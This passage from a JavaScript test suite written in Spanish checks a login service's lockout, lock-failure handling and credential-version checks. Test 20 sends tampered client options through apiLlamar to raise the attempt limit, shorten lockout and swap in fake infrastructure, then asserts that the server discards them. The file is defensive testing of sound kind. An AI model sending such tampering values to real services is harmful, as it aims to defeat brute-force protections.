    assert.strictEqual(lab.entorno.repo.getLogOperaciones().length - logsAntes, 1, 'Solo 1 fila de bloqueo en LOG_OPERACIONES');

    // 19b) Mismo camino para usuario inexistente: pasa por _conBloqueo_ y no escribe en hojas
    let locksNoExiste = 0;
    const origWait = lab.lock.waitLock;
    lab.lock.waitLock = () => { locksNoExiste += 1; return true; };
    const prepsNo = [];
    for (let i = 0; i < 10; i++) prepsNo.push(lab.servicio._fase1EntrarConClave_('no.existe.conc', 'Mala1234'));
    let invNo = 0;
    let bloqNo = 0;
    for (const p of prepsNo) {
      try { lab.servicio._fase2EntrarConClave_(p, false, 'PC'); } catch (e) {
        if (e.errorCode === 'CREDENCIALES_INVALIDAS') invNo++;
        else if (e.errorCode === 'BLOQUEADO') bloqNo++;
      }
    }
    lab.lock.waitLock = origWait;
    assert.strictEqual(locksNoExiste, 10, 'Usuario inexistente también pasa por el bloqueo');
    assert.strictEqual(invNo, 4);
    assert.strictEqual(bloqNo, 6);

    // 19c) Si no se consigue el bloqueo -> ERROR_SERVIDOR sin revelar si la contraseña era buena o mala
    const labLock = crearLab();
    const uL = labLock.servicio.crearUsuarioConClave('Lock Test', 'lock.test', 'CONSULTA');
    const sesL = labLock.servicio.estrenarClave('lock.test', uL.clave_temporal, 'ClaveLock2026!', false, 'PC');
    const uL2 = labLock.servicio.crearUsuarioConClave('Lock Temp', 'lock.temp', 'CONSULTA');
    const optsSinLock = Object.assign({}, labLock.opcionesServicio, {
      lock: { waitLock: () => { throw new Error('Lock timeout'); }, releaseLock: () => {} }
    });
    assert.deepStrictEqual(codigo.apiEntrarConClave('lock.test', 'ClaveLock2026!', false, 'PC', optsSinLock), { success: false, errorCode: 'ERROR_SERVIDOR' });
    assert.deepStrictEqual(codigo.apiEntrarConClave('lock.test', 'MalaClave123', false, 'PC', optsSinLock), { success: false, errorCode: 'ERROR_SERVIDOR' });
    assert.deepStrictEqual(codigo.apiEstrenarClave('lock.temp', uL2.clave_temporal, 'ClaveNuevaLock2026!', false, 'PC', optsSinLock), { success: false, errorCode: 'ERROR_SERVIDOR' });
    const gL = instalarGlobals(labLock);
    try {
      const rCamLock = codigo.apiLlamar(sesL.sesion, 'apiCambiarMiClave', ['ClaveLock2026!', 'ClaveLockDos2026!', optsSinLock]);
      assert.deepStrictEqual(rCamLock, { success: false, errorCode: 'ERROR_SERVIDOR' });
    } finally {
      gL.restaurar();
    }

    // 19d) Si clave_hash o version_credenciales cambian entre fase 1 y fase 2 -> CREDENCIALES_INVALIDAS
    const labChg = crearLab();
    const uC = labChg.servicio.crearUsuarioConClave('Cambio Fase', 'cambio.fase', 'ENCARGADO');
    labChg.servicio.estrenarClave('cambio.fase', uC.clave_temporal, 'ClaveFase2026!', false, 'PC');
    const prepBuena = labChg.servicio._fase1EntrarConClave_('cambio.fase', 'ClaveFase2026!');
    // Mientras tanto el admin cierra sus sesiones (sube version_credenciales)
    labChg.servicio.cerrarSesionesUsuario(uC.id_usuario);
    assert.throws(
      () => labChg.servicio._fase2EntrarConClave_(prepBuena, false, 'PC'),
      (err) => err.errorCode === 'CREDENCIALES_INVALIDAS'
    );

    // Igual en estrenarClave y cambiarMiClave
    const uC2 = labChg.servicio.crearUsuarioConClave('Cambio Estreno', 'cambio.estreno', 'CONSULTA');
    const prepEst = labChg.servicio._fase1EstrenarClave_('cambio.estreno', uC2.clave_temporal, 'NuevaEstreno2026!');
    labChg.servicio.restablecerClave(uC2.id_usuario);
    assert.throws(
      () => labChg.servicio._fase2EstrenarClave_(prepEst, false, 'PC'),
      (err) => err.errorCode === 'CREDENCIALES_INVALIDAS'
    );

    const prepCam = labChg.servicio._fase1CambiarMiClave_(uC.id_usuario, 'ClaveFase2026!', 'OtraFase2026!');
    labChg.servicio.restablecerClave(uC.id_usuario);
    assert.throws(
      () => labChg.servicio._fase2CambiarMiClave_(prepCam),
      (err) => err.errorCode === 'CREDENCIALES_INVALIDAS'
    );
  });

  // -------------------------------------------------------------------------
  // Ronda 1 — Punto 5: Opciones del navegador filtradas por dentro de apiLlamar
  // -------------------------------------------------------------------------
  runTest('20. Ronda 1 (P5): apiLlamar(apiCambiarMiClave) y demás api* de usuarios descartan intentosMaximos/bloqueoMinutos/objetos planos', () => {
    const lab = crearLab();
    const g = instalarGlobals(lab);
    try {
      const uAdm = lab.servicio.crearUsuarioConClave('Admin Cinco', 'admin.cinco', 'ADMIN');
      const sesAdm = lab.servicio.estrenarClave('admin.cinco', uAdm.clave_temporal, 'ClaveAdmin5_2026!', false, 'PC');
      const uCons = lab.servicio.crearUsuarioConClave('Cons Cinco', 'cons.cinco', 'CONSULTA');
      const sesCons = lab.servicio.estrenarClave('cons.cinco', uCons.clave_temporal, 'ClaveCons5_2026!', false, 'PC');

      // 5 fallos con { intentosMaximos: 1e6, bloqueoMinutos: 0.001 } DEBEN bloquear al 5º
      for (let i = 1; i <= 4; i++) {
        const r = codigo.apiLlamar(sesCons.sesion, 'apiCambiarMiClave', [
          'MalaActual999', 'ClaveNueva5_2026!', { intentosMaximos: 1e6, bloqueoMinutos: 0.001 }
        ]);
        assert.strictEqual(r.errorCode, 'CREDENCIALES_INVALIDAS');
      }
      const r5 = codigo.apiLlamar(sesCons.sesion, 'apiCambiarMiClave', [
        'MalaActual999', 'ClaveNueva5_2026!', { intentosMaximos: 1e6, bloqueoMinutos: 0.001 }
      ]);
      assert.strictEqual(r5.errorCode, 'BLOQUEADO', 'apiCambiarMiClave no puede aceptar intentosMaximos desde apiLlamar');

      // 5 segundos después sigue bloqueado (descartó bloqueoMinutos: 0.001)
      lab.reloj.avanzarSegundos(5);
      const r6 = codigo.apiLlamar(sesCons.sesion, 'apiCambiarMiClave', [
        'ClaveCons5_2026!', 'ClaveNueva5_2026!', { intentosMaximos: 1e6, bloqueoMinutos: 0.001 }
      ]);
      assert.strictEqual(r6.errorCode, 'BLOQUEADO');

      // Otras api* de usuarios con opciones hostiles { repository: {}, cache: {}, clock: 'x' } siguen usando la infraestructura real
      const lista = codigo.apiLlamar(sesAdm.sesion, 'apiListarUsuarios', [{ repository: {}, cache: {}, clock: 'x' }]);
      assert.ok(Array.isArray(lista) && lista.length === 2);
      const cierre = codigo.apiLlamar(sesAdm.sesion, 'apiCerrarSesionesUsuario', [uCons.id_usuario, { repository: {}, cache: {} }]);
      assert.strictEqual(cierre.success, true);
    } finally {
      g.restaurar();
    }
  });

  console.log('\n================================================================');
  console.log(` RESULTADOS SUITE T-087: ${passed} SUPERADAS | ${failed} FALLIDAS`);
  console.log('================================================================\n');

  if (failed > 0) process.exit(1);
}

main().catch(err => {
  console.error(err);
  process.exit(1);
});
